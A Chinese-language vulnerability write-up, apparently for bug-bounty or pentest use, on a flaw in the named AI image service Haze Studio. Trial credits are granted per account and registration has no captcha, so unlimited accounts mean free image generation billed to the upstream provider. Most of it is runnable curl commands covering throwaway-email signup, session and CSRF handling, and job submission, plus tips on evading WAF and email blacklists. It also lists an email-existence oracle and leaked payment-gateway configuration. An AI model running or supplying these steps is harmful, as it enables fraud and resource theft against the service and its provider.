# Haze Studio（hazephoto）trial 额度按账号独立发放 + 注册链无验证码 → 无限开号刷生图算力

## 0. 结论一句话

注册链零门槛（邮箱 OTP，无图形验证码 / 无手机号 / 无邀请码），注册即自动到账 trial 券池
（200 积分 = 20 次标准生图，`claimed_once=true` 无需领取），且按账号独立发放、无设备/IP 去重。
N 个邮箱 = N×20 次真实生图，直接烧上游服务商（yoimiya）计费。

## 1. 前置

- 一个能收信的邮箱；实测 mail.tm 一次性邮箱（`fldubai.com` 域）全自动可收，无需人工。
- 目标为自研 Node 后端，会话 Cookie 名 `haze_session`；写操作需 `X-CSRF-Token`（取自 `GET /api/auth/session`）。
- **必须直连**：`curl -k --noproxy '*'`（或 python `trust_env=False`）。走平台 mitm 代理该域会改写响应/不录制，
  是本类目标最常见的假阴性来源。
- 统一带正常 Chrome UA 与 `Origin: https://<host>`；请求串行、间隔 ≥3s。

```bash
B='https://hazephoto.<主域>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
J='Content-Type: application/json'
O="Origin: $B"
```

## 2. 复现步骤（顺序不能错）

### ① 发码：确认注册链无人机校验

```bash
curl -sk --noproxy '*' -A "$UA" -H "$J" -H "$O" \
  -X POST "$B/api/auth/email/otp" \
  -d '{"email":"<mail.tm 邮箱>"}' -D - -w '\n[%{http_code} %{size_download}B]\n'
```

判据：`200`，且 mail.tm 收件箱在数秒内收到 6 位数字验证码。**请求体与响应里都没有 captcha 字段** = 注册链可全自动脚本化。

### ② 注册：拿会话

```bash
curl -sk --noproxy '*' -A "$UA" -H "$J" -H "$O" -c ck.txt \
  -X POST "$B/api/auth/email/register" \
  -d '{"email":"<同邮箱>","code":"<6位码>","password":"<自设口令>"}' -D -
```

判据：`201`，响应含 `user.id`，`Set-Cookie: haze_session=...`。

### ③ 读额度：trial 在独立对象里，别看 credits

```bash
curl -sk --noproxy '*' -A "$UA" -H "$O" -b ck.txt "$B/api/me"
```

实测回显（每个新账号完全一致）：

```json
{
  "trial": {
    "enabled": true,
    "total_credits": 200,
    "total_generations": 20,
    "basic_generation_cost": 10,
    "available": 200,
    "reserved": 0,
    "remaining_generations": 20,
    "claimed_once": true
  },
  "credits": { "available": 0, "reserved": 0 },
  "subscription": null,
  "plan": { "id": "free" }
}
```

**判读要点**：`credits.available=0` 很容易被误判成「额度没到账」，实际可用额度在 `trial` 对象里；
`claimed_once=true` 说明发放是注册即完成、没有领取动作；`basic_generation_cost=10` × `total_generations=20` = 200，自洽。

### ④ 消耗：券池可用于真实生图任务，且提交时即刻扣减

先取 CSRF：

```bash
CSRF=$(curl -sk --noproxy '*' -A "$UA" -H "$O" -b ck.txt "$B/api/auth/session" | jq -r .csrf_token)
```

提交任务：

```bash
curl -sk --noproxy '*' -A "$UA" -H "$J" -H "$O" -b ck.txt -H "X-CSRF-Token: $CSRF" \
  -X POST "$B/api/jobs" \
  -d '{"kind":"ai-generate","input":{"model_id":"yoimiya-qwen-image","prompt":"a red apple on a wooden table, soft daylight, product photo"},"expected_credit_cost":10,"idempotency_key":"trial-proof-<ts>-<rand>"}'
```

判据（HTTP 202）：

```json
{"id":"<job-id>","status":"queued","cost":10,"credit_pool":"trial","provider":"yoimiya","upstream_submitted":false}
```

`credit_pool=trial` 是核心证据 —— 证明扣的是试用券池、走的是真实上游 provider。

### ⑤ 回读扣减：证明是"预留"而非"仅记录"

```bash
curl -sk --noproxy '*' -A "$UA" -H "$O" -b ck.txt "$B/api/me"
```

期望：`trial.available 200→190`、`trial.reserved 0→10`、`trial.remaining_generations 20→19`，而 `credits` 仍 `{0,0}`。

## 3. 判据与阴性对照

| 现象 | 结论 |
|---|---|
| 2 个以上独立账号 `trial.available` 都是 200 | 按账号独立发放 → 可无限刷（**必须至少 2 个账号**，单账号说明不了问题） |
| 注册链请求/响应无 captcha、无手机号、无邀请码，第三方邮箱能收到码 | 注册可自动化 |
| `POST /api/jobs` 返回 202 且 `credit_pool=trial`、`cost=10` | 券池真实可用，不是摆设字段 |
| `POST /api/jobs` 返回 402 / insufficient | 该实例券池不可用，本条不成立（属于另一形态：券池是空壳） |
| `trial.total_credits=0` 或 `claimed_once=false` 且需显式领取 | 属于另一形态，需先找到领取接口再评估 |

## 4. 失败时的常见原因（按概率排序）

1. **走了代理**：平台 mitm 代理对该域会改写响应或不录制，表现为全阴性。必须 `--noproxy '*'`。
2. **缺 `Origin` / 非浏览器 UA**：被 WAF 或 CSRF 中间件拦掉，表现为 403。
3. **`POST /api/jobs` 缺 `X-CSRF-Token`**：401/403，先 `GET /api/auth/session` 取 `csrf_token`。
4. **邮箱域被黑名单**：换 mail.tm 的另一个域重试；发码接口对已注册邮箱会回 409（这本身是另一个可用 oracle）。
5. **误读 `credits.available=0`**：以为没到账而提前放弃。额度在 `trial` 对象里，且只有提交任务后才会从 trial 扣。
6. **以为要等出图完成才扣分**：实测提交瞬间（202）就 `available-10 / reserved+10`，不必轮询终态即可判定。

## 5. 影响与边界

- 每个账号固定 20 次标准生图（10 分/次），无设备/IP 维度去重，成本仅为一次性邮箱。
- 消耗的是上游 `yoimiya` 服务商的真实计费资源，属于典型的「免费算力套利」。
- 验证纪律：本类只做**证明成立**（2–3 个账号 + 1 次真实任务）即可，不要批量开号刷图，避免变成对上游的 DoS/资源滥用。
- 未观测项：任务提交后未轮询至出图终态，出图成功率与上游内部计费链路形态未验证。

## 6. 同域可串联的条目

- 注册链邮箱存在性 oracle：`POST /api/auth/email/otp`（purpose=register）已注册 409/43B vs 未注册 200/103B，可先批量探测再决定用哪些邮箱开号。
- 订单域：`GET /api/orders/{id}` 向普通用户明文返回支付网关商户配置。
- API 商城域：`POST /api/api-store/orders` 未验证联系方式即覆写账户资料。